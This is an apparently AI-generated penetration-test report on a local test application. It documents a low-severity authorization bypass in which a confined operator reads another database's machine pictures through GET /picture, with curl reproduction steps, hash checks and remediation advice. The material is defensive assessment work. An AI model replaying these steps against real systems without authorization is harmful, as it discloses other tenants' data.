# Security Assessment Report

*Shannon — AI Pentester by Keygraph*

## Executive Summary
- Target: http://172.17.0.1:8766
- Assessment Date: 2026-12-21
- Scope: Injection, Cross-Site Scripting (XSS), Authentication, Authorization, Server-Side Request Forgery (SSRF)
- Exploitation: enabled
- Assessment Status: Completed with limitations
- Model: claude-opus-4-8

This assessment of http://172.17.0.1:8766 (conducted 2026-12-21) identified one confirmed vulnerability: a low-severity broken-access-control flaw on GET /picture, where the machine_db() lookup falls through to databases a non-admin operator is not assigned to, allowing horizontal cross-database read of measurement-point imagery. Injection and Cross-Site Scripting were assessed and yielded no confirmed exploitable findings. The Authentication and Server-Side Request Forgery (SSRF) classes did not complete and were NOT assessed in this run; their absence of findings must not be read as evidence that those classes are free of vulnerabilities.

## Limitations

- Authentication was not fully assessed.
- Server-Side Request Forgery was not fully assessed.

## Summary by Vulnerability Type

### Authorization

- **AUTHZ-01:** Operator Database Confinement Bypass via machine_db() Fall-Through on GET /picture (Low)

# Authorization Exploitation Evidence

## Successfully Exploited Vulnerabilities

### AUTHZ-01: Operator Database Confinement Bypass via machine_db() Fall-Through on GET /picture

**Summary:**
- **Severity:** Low
- **OWASP:** A01:2025 — Broken Access Control
- **Vulnerable location:** GET /picture?m={machine} — web_get.py:66 (operator db pinning) and web_dbchoice.py:72-80 (machine_db() search-list fall-through)
- **Auth state:** Authenticated non-admin operator (confined to a single assigned database)
- **Status:** Exploited
- **Prerequisites:** A valid operator (non-admin) session; at least two configured databases where the requested machine number is absent from the operator's assigned database but present in another; and a measurement-point picture already present on disk for the foreign machine. All three are the normal production state of this application. For the demonstration the operator account, the two database pictures, and the operator database assignment were created through the admin HTTP interface as setup.

**Overview:**
The GET /picture endpoint correctly pins a non-admin operator to their assigned database before resolving the requested machine, but the downstream resolver machine_db() treats that pinned value only as a search hint. It searches the pinned database first and then falls through every other configured database until it finds the requested machine number, with no check that the resolved database matches the operator's pinned database. This defeats the per-operator database confinement that is otherwise enforced across the application.

**Impact:**
A confined operator assigned to database CNTV retrieved a measurement-point picture belonging to machine YM-7001, which exists only in the unassigned database BONM — a horizontal, per-operator database confinement bypass. Any operator can read measurement-point pictures of machines in databases they are not assigned to, provided those pictures have been uploaded. In multi-site/multi-customer SQL Server deployments this constitutes cross-tenant information disclosure of another tenant's equipment imagery.

**Exploitation Steps:**

**Step 1: Setup via admin HTTP interface (establishes normal operating state)**

Authenticate as the administrator and capture the session cookie.

```bash
curl -s -i -c admin.txt -X POST http://172.17.0.1:8766/login \
  --data-urlencode 'user=$username' \
  --data-urlencode 'password=$password'
```

Re-using the admin cookie, (a) create an operator account, (b) upload a picture for a CNTV machine and one for a BONM-only machine, and (c) pin the operator's database to CNTV. The confirm_pw field satisfies the admin sudo step-up and equals the admin password.

```bash
# (a) create operator 'exptest'
curl -s -b admin.txt -X POST http://172.17.0.1:8766/admin/adduser \
  --data-urlencode 'confirm_pw=$password' \
  --data-urlencode 'name=exptest' \
  --data-urlencode 'password=operatorpass1'

# (b) upload one picture into CNTV (machine A-0002) and one into BONM (machine YM-7001)
curl -s -b admin.txt -X POST http://172.17.0.1:8766/pictures/upload \
  -F 'machine=A-0002' -F 'db=CNTV' -F 'picture=@cntv_pic.png;type=image/png'
curl -s -b admin.txt -X POST http://172.17.0.1:8766/pictures/upload \
  -F 'machine=YM-7001' -F 'db=BONM' -F 'picture=@bonm_pic.png;type=image/png'

# (c) pin operator's database to CNTV (normal admin report action)
curl -s -b admin.txt -X POST http://172.17.0.1:8766/devices \
  --data-urlencode 'db=CNTV' --data-urlencode 'selection_db=CNTV'
```

**Step 2: Log in as the confined operator and confirm non-admin confinement**

```bash
curl -s -i -c op.txt -X POST http://172.17.0.1:8766/login \
  --data-urlencode 'user=exptest' \
  --data-urlencode 'password=operatorpass1'
```

Confirm the session is a genuine non-admin operator — all admin routes return 403.

```bash
curl -s -b op.txt -o /dev/null -w '%{http_code}\n' http://172.17.0.1:8766/pictures  # -> 403
curl -s -b op.txt -o /dev/null -w '%{http_code}\n' http://172.17.0.1:8766/admin     # -> 403
curl -s -b op.txt -o /dev/null -w '%{http_code}\n' http://172.17.0.1:8766/db        # -> 403
```

**Step 3: Establish in-scope baseline**

Request the in-scope picture — machine A-0002 lives in the operator's assigned database CNTV.

```bash
curl -s -b op.txt -o op_A0002.bin -w 'status=%{http_code} ctype=%{content_type}\n' \
  'http://172.17.0.1:8766/picture?m=A-0002'
# -> status=200 ctype=image/png  (the CNTV picture; expected/authorized)
```

**Step 4: Trigger the cross-database fall-through**

Request machine YM-7001, which exists ONLY in database BONM — a database this operator is NOT assigned to. The server pins the operator to CNTV, but machine_db() falls through to BONM and serves its picture.

```bash
curl -s -b op.txt -o op_YM7001.bin -w 'status=%{http_code} ctype=%{content_type}\n' \
  'http://172.17.0.1:8766/picture?m=YM-7001'
# -> status=200 ctype=image/png  (the BONM picture — cross-database leak)
```

**Step 5: Verify the leaked bytes and the active db pin (negative control)**

```bash
md5sum op_A0002.bin op_YM7001.bin cntv_pic.png bonm_pic.png
# op_A0002.bin  == cntv_pic.png  (in-scope, CNTV)
# op_YM7001.bin == bonm_pic.png  (OUT-OF-SCOPE, BONM — bypass)

# control: forcing db=BONM on an in-scope machine still resolves to CNTV,
# confirming ?db= is ignored for operators yet the fall-through still leaks:
curl -s -b op.txt -o op_ctrl.bin 'http://172.17.0.1:8766/picture?m=A-0002&db=BONM'
md5sum op_ctrl.bin cntv_pic.png   # identical -> pin to CNTV is enforced
```

**Proof of Impact:**

The operator session was proven confined (all three admin routes returned HTTP 403) and its database pin was proven active (requesting A-0002 with ?db=BONM still returned the CNTV picture — the ?db= parameter is ignored for operators). Despite this confinement, the operator read the picture of machine YM-7001, which exists only in the unassigned database BONM.

```text
-- in-scope: m=A-0002 (CNTV) --
status=200 size=73 ctype=image/png
-- OUT-OF-SCOPE: m=YM-7001 (lives only in BONM) --
status=200 size=73 ctype=image/png
```

Byte-for-byte confirmation that the out-of-scope response is the BONM picture:

```text
116f65780b24f5eaab6decab183d2fff  op_A0002.bin     (returned, in-scope)
116f65780b24f5eaab6decab183d2fff  cntv_pic.png     (uploaded to CNTV)
2b4b404b3c4b4e7be8562f9efb5e199a  op_YM7001.bin    (returned, OUT-OF-SCOPE)
2b4b404b3c4b4e7be8562f9efb5e199a  bonm_pic.png     (uploaded to BONM)
```

The md5 of the operator's YM-7001 response equals the md5 of the picture uploaded into BONM, demonstrating the operator read a resource from a database outside its admin-assigned scope.

**Remediation:**
For non-admin requests, enforce that the resolved database equals the operator's pinned database before serving: after machine_db() resolves, require machine_db(...) == operator_db().name and return 404/403 otherwise. Better, pass the operator's pinned db to machine_db() as a hard filter rather than as the first entry of a fall-through search list. In web_dbchoice.py:72-80 the loop `for db in first + [d for d in src.list_databases() if d not in first]` should not iterate beyond the pinned database for confined operators — restrict the search set to [operator_db().name] when the caller is non-admin. The admin branch (db = qs.get('db')) is authorized for all databases by design.

**Notes:**

Root cause: in web_get.py:66 the operator's db is correctly pinned (db = operator_db().name), but it is passed to picture_of() -> machine_db() (web_dbchoice.py:72-80) only as the first entry of the search list; the loop returns whichever configured database contains the requested machine number, with no check that the resolved database equals the operator's pinned database.

The CI target runs on SPM_TEST_DATABASE=local mock data, which exposes two databases (CNTV: A-0002, H2-HD23; BONM: YM-7001), making the fall-through live-reproducible. A later Miscellaneous write-up (MISC-01) documented the same defect from a cross-tenant angle, additionally noting a 200-vs-404 cross-database machine-number existence oracle and a per-request all-databases query fan-out (resource-exhaustion lever), with the same leak reachable through the /preview rendering flow that builds /picture URLs via the same picture_of -> machine_db path.
